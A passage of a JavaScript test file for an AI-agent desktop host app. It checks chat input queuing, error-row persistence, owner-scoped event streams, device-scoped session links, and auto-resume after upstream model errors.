  const invoke = createHostService({ input: { ...h.queue, projection: h.queue.getProjection } });
  const routes = [
    ['set-expanded', { expanded: true }],
    ['set-interaction-lock', { lockId: 'fixture', locked: true }],
    ['set-edit-lock', { clientId: 'queued', locked: true }],
    ['projection', {}],
  ];
  const readProjections = async () => {
    const responses = [];
    for (const [route, body] of routes) {
      const response = await invoke('/api/input/' + route, { sessionId: id, ...body });
      assert.equal(response.status, 200, route);
      responses.push([route, response.body]);
    }
    return responses;
  };
  const pushed = () => h.events.filter(event => event.type === 'input_projection' && event.sessionId === id).at(-1)?.projection;
  await h.queue.enqueue(id, { clientId: 'lost', text: 'hello' });
  try {
    await writing.promise;
    assert.deepEqual(db.errorRows(id), []);
    for (const [route, projection] of [...await readProjections(), ['push', pushed()]]) {
      assert.match(projection.error, /vendor failed/, route);
      assert.equal(projection.errorPersistId, null, route);
      assert.equal(projection.errorInstanceId, undefined, route);
    }
    assert.equal(h.events.some(event => event.type === 'error_persisted' && event.sessionId === id), false);
  } finally { release.resolve(); }
  const event = await committed.promise;
  const instance = event.errorInstanceId;
  assert.equal(typeof instance, 'string');
  for (const [route, projection] of [['push', pushed()], ...await readProjections()]) {
    assert.equal(projection.errorInstanceId, instance, route);
    assert.equal(projection.errorPersistId, event.persistId, route);
  }
  assert.equal(h.queue.readErrorBinding(id, instance), event.persistId);
  assert.equal(h.queue.readErrorBinding('other-task', instance), undefined);
  const rows = db.db.prepare("SELECT role, content, client_id FROM messages WHERE session_id = 'undispatched' ORDER BY rowid").all();
  assert.deepEqual(rows.map(row => row.role), ['user', 'error']);
  assert.match(rows[1].content, /vendor failed/);
  assert.equal(rows[1].client_id, event.persistId);
  assert.match(h.queue.projection(id).error, /vendor failed/);
  assert.ok(h.maker.getSession(id), 'an ordinary failure keeps the runtime');
  await h.queue.clearError(id);
  assert.equal(h.queue.readErrorBinding(id, instance), undefined);
});

test('a committed send error projection reaches only the current owner subscription', { timeout: 30_000 }, async t => {
  const writing = Promise.withResolvers();
  const release = Promise.withResolvers();
  const settled = Promise.withResolvers();
  const id = 'owner-scoped-send-error';
  const { db, h } = await undispatchedFixture(t, 'vendor failed', async () => {
    writing.resolve();
    await release.promise;
  });
  await db.createTask(id);
  const events = createEventHub();
  t.after(h.onHubEvent(event => {
    events.publish(event);
    if (event.sessionId === id && event.type === 'error_persisted') settled.resolve(event.persistId);
  }));
  const ownerStamp = getActiveDataOwnerPushStamp();
  const previousStamp = { ...ownerStamp, ownerGeneration: ownerStamp.ownerGeneration - 1 };
  let activeStamp = previousStamp;
  const instanceId = 'fixture-owner-stream';
  const token = 'fixture-only';
  const server = createHostServer({ events, instanceId, token, requiresNativeOwnerEvent,
    readSessionOwnerStamp: () => activeStamp });
  await new Promise(resolve => server.listen(0, '127.0.0.1', resolve));
  t.after(() => { server.closeAllConnections(); server.close(); });

  async function subscribe(owner) {
    const response = await fetch('http://127.0.0.1:' + server.address().port + '/events?protocol=2', {
      headers: { authorization: 'Bearer ' + token, ...(owner && {
        'x-cindy-host-instance': instanceId, 'x-cindy-host-owner': owner.dataOwnerId,
        'x-cindy-host-owner-generation': String(owner.ownerGeneration),
      }) }, signal: AbortSignal.timeout(5000),
    });
    assert.equal(response.status, 200);
    return response.body.getReader();
  }
  async function readProjections(reader, persistId) {
    let stream = '';
    const decoder = new TextDecoder();
    try {
      while (!stream.includes('fixture_fence')) {
        const { done, value } = await reader.read();
        if (done) break;
        stream += decoder.decode(value, { stream: true });
      }
      return stream.split('\n').filter(line => line.startsWith('data: ')).map(line => JSON.parse(line.slice(6)))
        .filter(event => event.type === 'input_projection' && event.projection.errorPersistId === persistId);
    } finally { await reader.cancel(); }
  }

  await h.queue.enqueue(id, { clientId: 'input', text: 'hello' });
  try {
    await writing.promise;
    const staleBrowser = await subscribe();
    activeStamp = ownerStamp;
    const staleOwner = await subscribe({ ...ownerStamp, dataOwnerId: 'another-owner' });
    const staleGeneration = await subscribe(previousStamp);
    const current = await subscribe(ownerStamp);
    const browser = await subscribe();
    release.resolve();
    const persistId = await settled.promise;
    events.publish({ type: 'fixture_fence' });
    const results = await Promise.all([staleOwner, staleGeneration, staleBrowser, current, browser]
      .map(reader => readProjections(reader, persistId)));
    assert.deepEqual(results.map(projections => projections.length), [0, 0, 0, 1, 1]);
    assert.deepEqual(results[3][0].ownerStamp, ownerStamp);
    assert.equal(requiresNativeOwnerEvent(results[3][0]), true);
    assert.equal(results[4][0].ownerStamp, undefined);
  } finally { release.resolve(); }
});

test('a Pi prompt timeout after the user turn is stored also closes the stuck runtime', { timeout: 30_000 }, async t => {
  const { db, h } = await undispatchedFixture(t, 'Pi RPC timeout after 30000ms: prompt');
  await db.createTask('pi-timeout');
  await h.queue.enqueue('pi-timeout', { clientId: 'stuck', text: 'hello' });
  await waitFor(() => db.errorRows('pi-timeout').length > 0);
  await waitFor(() => !h.maker.getSession('pi-timeout'));
  const [error] = db.db.prepare("SELECT agent_meta FROM messages WHERE session_id = 'pi-timeout' AND role = 'error'").all();
  assert.ok(error);
});

test('a retried turn hides the user row and error row it replaces', { timeout: 30_000 }, async t => {
  const db = await recoveryDatabase(t);
  await db.createTask('retry-task');
  await db.persistMessage('retry-task', { clientId: 'old-user', role: 'user', content: 'hello' });
  await db.persistMessage('retry-task', { clientId: 'old-error', role: 'error', content: 'failed' });
  await db.persistMessage('retry-task', { clientId: 'retry-user', role: 'user', content: 'hello' });
  const events = [];
  const recovery = createHostMessageRecovery({ getOwner: getCurrentDbClientSnapshot, publish: event => events.push(event) });
  const hidden = await recovery.supersedeRetriedUserTurn('retry-task', { supersededUserClientId: 'old-user', retryUserClientId: 'retry-user' });
  assert.deepEqual(hidden.sort(), ['old-error', 'old-user']);
  const visible = db.db.prepare("SELECT client_id FROM messages WHERE session_id = 'retry-task' AND rewind_at IS NULL").all();
  assert.deepEqual(visible.map(row => row.client_id), ['retry-user']);
  assert.equal(events.filter(event => event.type === 'message_deleted').length, 1);
});

test('Host session chips use bounded history only for this device on new and restored tasks', async t => {
  const h = createHarness({ getLocalDeviceId: () => 'host-A' });
  t.after(() => h.queue.dispose());
  const href = 'cindy://session/quoted?device=host-A';
  for (const id of ['new-task', 'restored-task']) {
    if (id === 'restored-task') await h.queue.restoreSession(id, async () => {});
    await enqueue(h, id, {
      clientId: id + '-ref', text: href,
      agentReferences: [{ kind: 'session', start: 0, end: href.length, href, sessionId: 'quoted', title: 'Quoted' }],
    });
    const wire = h.maker.getSession(id).sent[0];
    assert.match(wire, /\[Referenced conversation\]/);
    assert.match(wire, /Session ID: "quoted"/);
    if (id === 'new-task') {
      assert.match(wire, /\[Session links note\].+get_chat_history.+session_ids=\["<id>"\], limit=20/);
    } else {
      assert.match(wire, /Action: .+get_chat_history.+session_ids=\["quoted"\], limit=20/);
    }
    assert.doesNotMatch(wire, /another computer|host-A::|get_task_digest|send_to_session/);
  }
});

test('Host plain session links require a matching local device before suggesting history', async t => {
  let localDeviceId = 'host-A';
  const h = createHarness({ getLocalDeviceId: () => localDeviceId });
  t.after(() => h.queue.dispose());
  const link = async (id, device) => {
    await enqueue(h, id, { clientId: id + '-ref', text: 'read cindy://session/quoted?device=' + device });
    return h.maker.getSession(id).sent[0];
  };
  const local = await link('same-device', 'host-A');
  assert.match(local, /get_chat_history/);
  assert.doesNotMatch(local, /another computer|cross-computer reading is unavailable/);
  const other = await link('other-device', 'host-B');
  localDeviceId = null;
  for (const wire of [other, await link('unknown-device', 'host-A')]) {
    assert.doesNotMatch(wire, /get_chat_history/);
    assert.match(wire, /cross-computer reading is unavailable/);
  }
});

test('Host sends its own message body only for links to this device', async t => {
  let localDeviceId = 'host-A';
  const h = createHarness({ getLocalDeviceId: () => localDeviceId });
  t.after(() => h.queue.dispose());
  const { sessions, messages } = await import('../../../desktop/src/main/localDb/schema.ts');
  const { eq } = await import('drizzle-orm');
  const db = unitDatabase.drizzle;
  await db.insert(sessions).values({ id: 'quoted-source', title: 'Quoted', workingDir: '/tmp', model: 'fixture', createdAt: 1, updatedAt: 1 });
  await db.insert(messages).values({ id: 'quoted-row', clientId: 'quoted-message', sessionId: 'quoted-source', role: 'assistant', content: 'Host body', createdAt: 100 });
  t.after(async () => {
    await db.delete(messages).where(eq(messages.sessionId, 'quoted-source'));
    await db.delete(sessions).where(eq(sessions.id, 'quoted-source'));
  });
  let count = 0;
  const send = async (device, captured) => {
    const id = 'quoting-task-' + count++;
    const href = 'cindy://session/quoted-source?message=quoted-message' + (device ? '&device=' + encodeURIComponent(device) : '');
    const agentReferences = [{ kind: 'message', start: 0, end: href.length, href,
      sessionId: 'quoted-source', messageClientId: 'quoted-message', ...(captured ? { text: captured } : {}) }];
    await enqueue(h, id, { clientId: id + '-ref', text: href, agentReferences, persistedContent: JSON.stringify({ text: href, agentReferences }) });
    const wire = h.maker.getSession(id).sent[0];
    const saved = JSON.parse(h.persisted.find(row => row.clientId === id + '-ref').content);
    assert.equal(saved.text, href);
    const body = wire.match(/Content:\n(.*)\n/)[1];
    assert.equal(saved.agentReferences[0].text ?? '(message content unavailable)', body);
    return body;
  };
  const unavailable = '(message content unavailable)';
  assert.equal(await send('host-B', 'Other body'), 'Other body');
  assert.equal(await send('host-B'), unavailable);
  assert.equal(await send(sharedTaskHostPeer('task-1', 'host-B'), 'Other body'), 'Other body');
  assert.equal(await send('host-A', 'Captured body'), 'Host body');
  assert.equal(await send(sharedTaskHostPeer('task-1', 'host-A'), 'Captured body'), 'Host body');
  assert.equal(await send(undefined, 'Captured body'), 'Host body');
  localDeviceId = null;
  assert.equal(await send('host-A', 'Captured body'), unavailable);
  localDeviceId = 'host-A';
  await db.update(messages).set({ rewindAt: 200 }).where(eq(messages.id, 'quoted-row'));
  assert.equal(await send('host-A', 'Captured body'), unavailable);
  assert.equal(await send(sharedTaskHostPeer('task-1', 'host-A'), 'Captured body'), unavailable);
});

test('Host session links follow device changes while waiting on the same task', { timeout: ENQUEUE_EVENT_LIMIT_MS }, async t => {
  let localDeviceId = 'host-A';
  const h = createHarness({ getLocalDeviceId: () => localDeviceId });
  t.after(() => h.queue.dispose());
  for (const id of ['created-task', 'restored-task']) {
    localDeviceId = 'host-A';
    if (id === 'restored-task') await h.queue.restoreSession(id, async () => {});
    await enqueue(h, id, { clientId: id + '-first', text: 'read cindy://session/quoted?device=host-A' });
    const session = h.maker.getSession(id);
    assert.match(session.sent[0], /get_chat_history/);
    assert.doesNotMatch(session.sent[0], /cross-computer reading is unavailable/);
    const send = async (current, target, chip = false) => {
      const count = session.sent.length;
      const href = 'cindy://session/quoted?device=' + target;
      await h.queue.enqueue(id, {
        clientId: id + '-ref-' + count, text: chip ? href : 'read ' + href,
        ...(chip ? { agentReferences: [{ kind: 'session', start: 0, end: href.length, href, sessionId: 'quoted', title: 'Quoted' }] } : {}),
      });
      assert.equal(session.sent.length, count);
      localDeviceId = current;
      const sent = Promise.withResolvers();
      const off = h.maker.onSent(sessionId => { if (sessionId === id) sent.resolve(); });
      try {
        session.emit({ type: 'done', data: {} });
        await sent.promise;
      } finally { off(); }
      assert.equal(h.maker.getSession(id), session);
      assert.equal(session.sent.length, count + 1);
      const wire = session.sent[count];
      if (chip) assert.match(wire, /\[Referenced conversation\]/);
      return wire;
    };
    const local = await send('host-B', 'host-B');
    assert.match(local, /get_chat_history/);
    assert.doesNotMatch(local, /another computer|cross-computer reading is unavailable/);
    for (const wire of [await send('host-B', 'host-A'), await send(null, 'host-B'), await send(null, 'host-A')]) {
      assert.doesNotMatch(wire, /get_chat_history/);
      assert.match(wire, /cross-computer reading is unavailable/);
    }
    const restored = await send('host-A', 'host-A', true);
    assert.match(restored, /get_chat_history/);
    assert.doesNotMatch(restored, /another computer/);
    const foreign = await send('host-B', 'host-A', true);
    assert.match(foreign, /another computer/);
    assert.doesNotMatch(foreign, /get_chat_history/);
  }
});

test('a send skips plain session history, carries a raw anchor message, and leaves out remote tasks', { timeout: 30_000 }, async t => {
  t = lifoCleanup(t);
  const db = await recoveryDatabase(t);
  const h = createHarness({ persistMessage: db.persistMessage, getOwner: getCurrentDbClientSnapshot,
    resolveSessionReferences: (refs, options) => resolveSessionReferencesWithPorts({
      getSelfDeviceId: () => 'host-device',
      invokeRemote: async () => ({ ok: false, error: { code: 'NOT_CONNECTED', message: 'Host has no Device Link' } }),
    }, refs, options),
    readSession: async id => ({ id, status: 'active', agentKind: 'claude-code', model: 'm', workingDir: db.root,
      providerId: 'xd', permissionMode: 'ask', planModeEnabled: false }) });
  t.after(() => h.queue.dispose());
  await db.createTask('quoted');
  await db.persistMessage('quoted', { clientId: 'q-user', role: 'user', content: 'the quoted question' });
  await db.persistMessage('quoted', { clientId: 'q-reply', role: 'assistant', content: 'the quoted answer' });

  await db.createTask('plain-quoting');
  await enqueue(h, 'plain-quoting', { clientId: 'plain-ref', text: 'check cindy://session/quoted', sessionRefs: [{ sessionId: 'quoted' }] });
  const plainWire = JSON.stringify(h.maker.getSession('plain-quoting').sent[0]);
  assert.match(plainWire, /check cindy:\/\/session\/quoted/);
  assert.match(plainWire, /\[Session links note\]/);
  assert.match(plainWire, /get_chat_history/);
  assert.match(plainWire, /limit=20/);
  assert.doesNotMatch(plainWire, /get_task_digest/);
  assert.doesNotMatch(plainWire, /send_to_session/);
  assert.doesNotMatch(plainWire, /the quoted question|the quoted answer/);

  await db.createTask('quoting');
  await enqueue(h, 'quoting', { clientId: 'with-ref', text: 'look at this', sessionRefs: [{ sessionId: 'quoted', messageClientId: 'q-reply' }] });
  const wire = JSON.stringify(h.maker.getSession('quoting').sent[0]);
  assert.match(wire, /the quoted answer/);
  assert.doesNotMatch(wire, /the quoted question/);

  await db.createTask('remote-quoting');
  await enqueue(h, 'remote-quoting', {
    clientId: 'remote-ref',
    text: 'and this',
    sessionRefs: [{ sessionId: 'elsewhere', deviceId: 'other-device', messageClientId: 'm-1' }],
  });
  assert.equal(JSON.stringify(h.maker.getSession('remote-quoting').sent[0]), JSON.stringify('and this'));
});

async function chatFixture(t, { failAfterAccept = false } = {}) {
  t = lifoCleanup(t);
  const hub = createEventHub();
  const db = await recoveryDatabase(t);
  const h = createHarness({ hub,
    persistMessage: createHostMessageStore({ getOwner: getCurrentDbClientSnapshot, publish: event => hub.publish(event) }),
    getOwner: getCurrentDbClientSnapshot, getPersistedClientIds: getPersistedInputClientIds,
    readSession: async id => ({ id, status: 'active', agentKind: 'claude-code', model: 'm', workingDir: db.root,
      providerId: 'xd', permissionMode: 'ask', planModeEnabled: false }) });
  t.after(() => h.queue.dispose());
  if (failAfterAccept) {
    const create = h.maker.createSession.bind(h.maker);
    h.maker.createSession = async opts => {
      const session = await create(opts);
      session.send = async (_text, sendOpts = {}) => {
        sendOpts.onTurnReserved?.(++session.generation);
        await sendOpts.beforeProviderStart?.();
        await sendOpts.onAccepted?.(sendOpts.signal);
        throw new Error('vendor failed');
      };
      return session;
    };
  }
  const open = async (id, clientId) => {
    const writes = [];
    const response = Object.assign(new EventEmitter(), {
      writableEnded: false, headersSent: false,
      writeHead(status) { this.statusCode = status; this.headersSent = true; },
      write(chunk) { writes.push(String(chunk)); },
      end(chunk) { if (chunk) writes.push(String(chunk)); this.writableEnded = true; this.emit('close'); },
    });
    const chat = createChatHandler({ events: hub, readSession: async sid => ({ id: sid, status: 'active' }),
      createSession: async () => { throw new Error('the task exists'); },
      enqueue: (sid, input) => h.queue.enqueue(sid, input), inputStatus: (sid, cid) => h.queue.inputStatus(sid, cid) });
    await chat(Readable.from([Buffer.from(JSON.stringify({ sessionId: id, clientId, prompt: 'hello' }))]), response);
    const streamed = () => writes.join('').split('\n\n').filter(line => line.startsWith('data: ')).map(line => JSON.parse(line.slice(6)));
    return { response, streamed };
  };
  return { db, h, open };
}

test('/api/chat: a stored turn that fails to dispatch streams its error row, then its interrupted receipt, and ends; a reconnect ends at once', { timeout: 30_000 }, async t => {
  const c = await chatFixture(t, { failAfterAccept: true });
  await c.db.createTask('chat-undispatched');
  const first = await c.open('chat-undispatched', 'chat-lost');
  await waitFor(() => first.response.writableEnded);
  const types = first.streamed().map(event => event.type);
  const errorRow = types.indexOf('error_persisted');
  const receipt = first.streamed().findIndex(event => event.type === 'input_receipt' && event.inputClientId === 'chat-lost');
  assert.ok(errorRow >= 0 && receipt > errorRow, `error row, then receipt: ${types.join(',')}`);
  assert.equal(first.streamed()[receipt].status, 'interrupted');
  assert.equal(first.streamed().filter(event => event.type === 'input_receipt').length, 1);
  assert.equal(c.db.errorRows('chat-undispatched').length, 1);

  const again = await c.open('chat-undispatched', 'chat-lost');
  assert.equal(again.response.writableEnded, true, 'the reconnect ends at once');
  assert.deepEqual(again.streamed().filter(event => event.type === 'input_receipt').map(event => event.status), ['interrupted']);
  assert.equal(c.db.errorRows('chat-undispatched').length, 1, 'the reconnect does not resend');
});

test('/api/chat: an error after dispatch ends the stream on its terminal event, with no interrupted receipt', { timeout: 30_000 }, async t => {
  const c = await chatFixture(t);
  await c.db.createTask('chat-terminal');
  const stream = await c.open('chat-terminal', 'chat-runs');
  await waitFor(() => c.h.maker.getSession('chat-terminal')?.sent.length === 1);
  const session = c.h.maker.getSession('chat-terminal');
  session.emit({ type: 'error', data: { message: 'model failed' }, sessionTurnGeneration: session.generation, sessionInstanceId: session.instanceId });
  await waitFor(() => stream.response.writableEnded);
  assert.equal(stream.streamed().filter(event => event.type === 'input_receipt').length, 0);
  assert.ok(stream.streamed().some(event => event.type === 'error' && event.inputClientId === 'chat-runs'));
});

test('/api/chat: a reconnect while context recovery rebuilds stays open and ends after the replay', { timeout: 30_000 }, async t => {
  t = lifoCleanup(t);
  const hub = createEventHub();
  const r = await assembledRecovery(t, { hub });
  const { maker, queue } = r.h;
  const instanceId = 'fixture-recovery-host';
  const token = 'fixture-only';
  const auth = () => ({ ...getActiveDataOwnerPushStamp(), canEnterApp: true });
  const bindings = createHostIpcBindings({
    skillhub: { getMaker: () => maker, getManagedSkillRoots: () => [] },
    taskProjections: {
      isTurnRunning: queue.isTurnRunning,
      isTurnContinuationPending: queue.isTurnContinuationPending,
      isLiveTurnRunning: queue.isLiveTurnRunning,
    },
  }, testAssemblyContext());
  const ipcRoute = createHostIpcRoute({
    bindings, instanceId, readOwnerStamp: getActiveDataOwnerPushStamp,
    assertWritable: () => assert.fail('turn-active must use the read-only route'),
  });
  const server = createHostServer({ ipcRoute, instanceId, token, getAuthState: auth, isOwnerReady: () => true });
  await new Promise(resolve => server.listen(0, '127.0.0.1', resolve));
  t.after(async () => {
    server.closeAllConnections();
    await new Promise(resolve => server.close(resolve));
  });
  const proxy = createHostIpcProxy({
    instanceId, token, baseUrl: `http://127.0.0.1:${server.address().port}`,
    readOwner: auth, applyAuthState() {},
  });
  const entry = findHostIpcEntry('maker:session:turn-active');
  const readTurn = () => proxy.invoke(entry, ['reconnect-recovery']);

  const rebuild = Promise.withResolvers();
  t.after(() => rebuild.resolve());
  const close = maker.closeSession.bind(maker);
  const closing = Promise.withResolvers();
  maker.closeSession = async id => { closing.resolve(); await rebuild.promise; return close(id); };
  const first = await r.overflow('reconnect-recovery');
  await closing.promise;
  await waitFor(() => !queue.isTurnRunning('reconnect-recovery'));
  assert.equal(first.isTurnRunning(), false);
  assert.equal(queue.isTurnRecovering('reconnect-recovery'), true);
  assert.equal(await queue.inputStatus('reconnect-recovery', 'reconnect-recovery-input'), 'running');
  const writes = [];
  const response = Object.assign(new EventEmitter(), {
    writableEnded: false, headersSent: false,
    writeHead(status) { this.statusCode = status; this.headersSent = true; },
    write(chunk) { writes.push(String(chunk)); },
    end(chunk) { if (chunk) writes.push(String(chunk)); this.writableEnded = true; this.emit('close'); },
  });
  const chat = createChatHandler({ events: hub, readSession: async id => ({ id, status: 'active' }),
    createSession: async () => { throw new Error('the task exists'); },
    enqueue: (id, input) => r.h.queue.enqueue(id, input), inputStatus: (id, clientId) => r.h.queue.inputStatus(id, clientId) });
  await chat(Readable.from([Buffer.from(JSON.stringify({ sessionId: 'reconnect-recovery', clientId: 'reconnect-recovery-input', prompt: 'long task' }))]), response);
  assert.equal(response.writableEnded, false, 'the reconnect stays open while the recovery rebuilds');
  assert.deepEqual(await readTurn(), { inTurn: true }, 'active while the SDK session rebuilds');
  rebuild.resolve();
  await waitFor(() => { const next = r.h.maker.sessions.get('reconnect-recovery'); return next && next !== first && next.sent.length === 1; });
  const replayed = r.h.maker.sessions.get('reconnect-recovery');
  assert.deepEqual(await readTurn(), { inTurn: true }, 'active while replaying the same input');
  const stamp = { sessionTurnGeneration: replayed.generation, sessionInstanceId: replayed.instanceId };
  replayed.emit({ type: 'text', data: { text: 'replayed answer' }, ...stamp });
  replayed.emit({ type: 'done', data: {}, ...stamp });
  await waitFor(() => response.writableEnded);
  const streamed = writes.join('').split('\n\n').filter(line => line.startsWith('data: ')).map(line => JSON.parse(line.slice(6)));
  assert.ok(streamed.some(event => event.type === 'text' && event.inputClientId === 'reconnect-recovery-input'), 'the replay\'s answer reaches the reconnect');
  assert.equal(streamed.filter(event => event.type === 'input_receipt' && event.status === 'interrupted').length, 0);
  await waitFor(() => !r.h.queue.projection('reconnect-recovery').turnInProgress);
  assert.deepEqual(await readTurn(), { inTurn: false }, 'idle after the final writes settle');
});


const INTERRUPTION = { message: 'Upstream overloaded', reason: 'upstream-overload', isTerminal: true };
async function resumeHarness(t, overrides = {}) {
  const hub = createEventHub();
  const h = createHarness({ hub, hasAssistantProgressAfter: async () => true, ...overrides });
  const writes = [];
  const response = Object.assign(new EventEmitter(), {
    writableEnded: false, headersSent: false,
    writeHead() { this.headersSent = true; },
    write(chunk) { writes.push(String(chunk)); },
    end(chunk) { if (chunk) writes.push(String(chunk)); this.writableEnded = true; this.emit('close'); },
  });
  const chat = createChatHandler({ events: hub, readSession: async id => ({ id, status: 'active' }),
    enqueue: (id, input) => h.queue.enqueue(id, input), inputStatus: (id, clientId) => h.queue.inputStatus(id, clientId) });
  await chat(Readable.from([Buffer.from(JSON.stringify({ sessionId: 'r', clientId: 'a', prompt: 'long job' }))]), response);
  await waitFor(() => h.maker.sessions.get('r')?.sent.length === 1);
  const session = h.maker.sessions.get('r');
  t.mock.timers.enable({ apis: ['setTimeout'] });
  const streamed = () => writes.filter(w => w.startsWith('data:')).map(w => JSON.parse(w.slice(5)));
  const errorRows = () => h.persisted.filter(row => row.role === 'error');
  const interrupt = async (failure = INTERRUPTION) => {
    const token = session.sendOptions.at(-1)?.turnAttemptToken;
    const stamp = typeof token === 'number' ? { turnAttemptToken: token } : {};
    session.emit({ type: 'text', data: { text: 'half done', isFinal: true }, ...stamp });
    session.emit({ type: 'error', data: { ...failure }, ...stamp });
    await settle();
  };
  const dispatched = count => settleUntil(() => session.sent.length >= count, `${count} message(s) sent to the engine`);
  const backoff = async (sent) => {
    for (let i = 0; i < 100 && session.sent.length < sent; i += 1) { t.mock.timers.tick(500); await settle(); }
    await dispatched(sent);
  };
  return { h, session, response, streamed, errorRows, interrupt, backoff, dispatched };
}

test('auto-resume exit 1: the resumed turn answers the input and ends its stream, with no error row', async t => {
  const r = await resumeHarness(t);
  const { queue } = r.h;
  t.after(async () => { t.mock.timers.reset(); await queue.dispose(); });
  const readTurn = makerTaskProjectionsIpcBindings({ taskProjections: queue })['maker:session:turn-active'];
  await r.interrupt();
  assert.equal(r.response.writableEnded, false, 'the stream follows the resume');
  assert.ok(r.streamed().some(e => e.type === 'error' && e.autoResumePending?.attempt === 1));
  assert.equal(await r.h.queue.inputStatus('r', 'a'), 'running');
  assert.equal(queue.isTurnRunning('r'), false);
  assert.equal(queue.isTurnRecovering('r'), false);
  assert.equal(r.session.isTurnRunning(), false);
  assert.deepEqual(readTurn(['r']), { inTurn: true });
  await r.backoff(2);
  r.session.emit({ type: 'text', data: { text: 'resumed and finished', isFinal: true } });
  r.session.emit({ type: 'done', data: {} });
  await settle();
  assert.equal(r.response.writableEnded, true);
  assert.ok(r.streamed().some(e => e.type === 'text' && e.autoResumeOf === 'a'));
  assert.deepEqual(r.errorRows(), []);
  assert.deepEqual(readTurn(['r']), { inTurn: false });
});

test('auto-resume exit 2: interruptions until the budget is spent end the stream on the last error, written once', async t => {
  const r = await resumeHarness(t);
  for (let sent = 2; sent < INTERRUPTED_TURN_MAX_EPISODE_ATTEMPTS * 2 + 2; sent += 1) {
    await r.interrupt({ reason: 'codex_reconnect_stalled', message: 'Model reconnect timed out.', isTerminal: true });
    if (r.response.writableEnded) break;
    await r.backoff(sent);
  }
  assert.equal(r.response.writableEnded, true);
  assert.ok(r.session.sent.length > 2, `resumed ${r.session.sent.length - 1} time(s)`);
  const last = r.streamed().filter(e => e.type === 'error').at(-1);
  assert.equal(last.autoResumePending, undefined);
  assert.equal(last.data.reconnectHandoff, 'exhausted');
  assert.equal(r.errorRows().length, 1);
  assert.equal(r.errorRows()[0].content.reconnectHandoff, 'exhausted');
  t.mock.timers.reset();
  await r.h.queue.dispose();
});

test('auto-resume Antigravity transient 404: Host fails fast on fresh first beat and rebuilds after observed progress or native resume', async t => {
  const AGY_PROVIDER = 'acp-plugin:_root__cindy-antigravity-acp:agy';
  const AGY_404 = {
    reason: 'acp-request-failed',
    message: 'ACP session/prompt failed (-32603): NOT_FOUND (code 404): Requested entity was not found.',
    isTerminal: true,
  };
  const agyOverrides = {
    readSession: async sessionId => ({
      id: sessionId,
      status: 'active',
      agentKind: 'acp',
      model: 'gemini-4-neon',
      workingDir: os.tmpdir(),
      providerId: AGY_PROVIDER,
      permissionMode: 'ask',
      planModeEnabled: false,
    }),
  };

  const fresh = await resumeHarness(t, agyOverrides);
  try {
    fresh.session.emit({ type: 'error', data: AGY_404 });
    await settle();
    assert.equal(fresh.response.writableEnded, true, 'fresh first-beat 404 must fail fast');
    assert.equal(fresh.streamed().find(e => e.type === 'error')?.autoResumePending, undefined);
    assert.equal(fresh.errorRows().length, 1);
    assert.equal(fresh.session.sent.length, 1);
  } finally {
    t.mock.timers.reset();
    await fresh.h.queue.dispose();
  }

  const progressed = await resumeHarness(t, agyOverrides);
  try {
    const firstSession = progressed.session;
    firstSession.emit({ type: 'text', data: { text: 'inspected files', isFinal: true } });
    firstSession.emit({ type: 'error', data: AGY_404 });
    await settle();
    assert.equal(progressed.response.writableEnded, false, 'mid-turn 404 after output must auto-resume');
    const pending = progressed.streamed().find(e => e.type === 'error')?.autoResumePending;
    assert.equal(pending?.reason, ACP_TRANSIENT_ENTITY_NOT_FOUND_AUTO_RESUME_REASON);
    assert.equal(pending?.attempt, 1);
    assert.equal(pending?.maxAttempts, ACP_TRANSIENT_ENTITY_NOT_FOUND_MAX_CONSECUTIVE_ATTEMPTS);

    for (let i = 0; i < 100; i += 1) {
      const current = progressed.h.maker.sessions.get('r');
      if (current && current !== firstSession && current.sent.length >= 1) break;
      t.mock.timers.tick(500);
      await settle();
    }
    const rebuiltSession = progressed.h.maker.sessions.get('r');
    assert.ok(rebuiltSession && rebuiltSession !== firstSession, 'stale runtime must be closed and rebuilt on retry');
    assert.equal(getSessionProvider('r'), AGY_PROVIDER, 'closeRuntime rebuild must keep session provider');
    rebuiltSession.emit({ type: 'text', data: { text: 'finished after rebuild', isFinal: true } });
    rebuiltSession.emit({ type: 'done', data: {} });
    await settle();
    assert.equal(progressed.response.writableEnded, true);
    assert.deepEqual(progressed.errorRows(), []);
  } finally {
    t.mock.timers.reset();
    await progressed.h.queue.dispose();
  }

  const resumed = await resumeHarness(t, agyOverrides);
  try {
    resumed.session.resumedFromNativeSession = true;
    resumed.session.emit({ type: 'error', data: AGY_404 });
    await settle();
    assert.equal(resumed.response.writableEnded, false, 'resumed native session 404 must auto-resume');
    const pending = resumed.streamed().find(e => e.type === 'error')?.autoResumePending;
    assert.equal(pending?.reason, ACP_TRANSIENT_ENTITY_NOT_FOUND_AUTO_RESUME_REASON);
    assert.equal(pending?.attempt, 1);
    assert.equal(pending?.maxAttempts, ACP_TRANSIENT_ENTITY_NOT_FOUND_MAX_CONSECUTIVE_ATTEMPTS);
  } finally {
    t.mock.timers.reset();
    await resumed.h.queue.dispose();
  }
});

test('auto-resume Antigravity transient 400: Host fails fast on fresh first beat and rebuilds after tool progress or native resume', async t => {
  const AGY_PROVIDER = 'acp-plugin:_root__cindy-antigravity-acp:agy';
  const AGY_400 = {
    reason: 'acp-request-failed',
    message: 'ACP session/prompt failed (-32603): INVALID_ARGUMENT (code 400): Request contains an invalid argument.',
    isTerminal: true,
  };
  const agyOverrides = {
    readSession: async sessionId => ({
      id: sessionId,
      status: 'active',
      agentKind: 'acp',
      model: 'gemini-4-neon',
      workingDir: os.tmpdir(),
      providerId: AGY_PROVIDER,
      permissionMode: 'ask',
      planModeEnabled: false,
    }),
  };

  const fresh = await resumeHarness(t, agyOverrides);
  try {
    fresh.session.emit({ type: 'error', data: AGY_400 });
    await settle();
    assert.equal(fresh.response.writableEnded, true, 'fresh first-beat 400 must fail fast');
    assert.equal(fresh.streamed().find(e => e.type === 'error')?.autoResumePending, undefined);
    assert.equal(fresh.errorRows().length, 1);
    assert.equal(fresh.session.sent.length, 1);
  } finally {
    t.mock.timers.reset();
    await fresh.h.queue.dispose();
  }

  const progressed = await resumeHarness(t, agyOverrides);
  try {
    const firstSession = progressed.session;
    firstSession.emit({ type: 'tool_use', data: { id: 'tool-1', name: 'slack_list_tools', input: {} } });
    firstSession.emit({ type: 'error', data: AGY_400 });
    await settle();
    assert.equal(progressed.response.writableEnded, false, 'mid-turn 400 after tool progress must auto-resume');
    const pending = progressed.streamed().find(e => e.type === 'error')?.autoResumePending;
    assert.equal(pending?.reason, ACP_TRANSIENT_INVALID_ARGUMENT_AUTO_RESUME_REASON);
    assert.equal(pending?.attempt, 1);
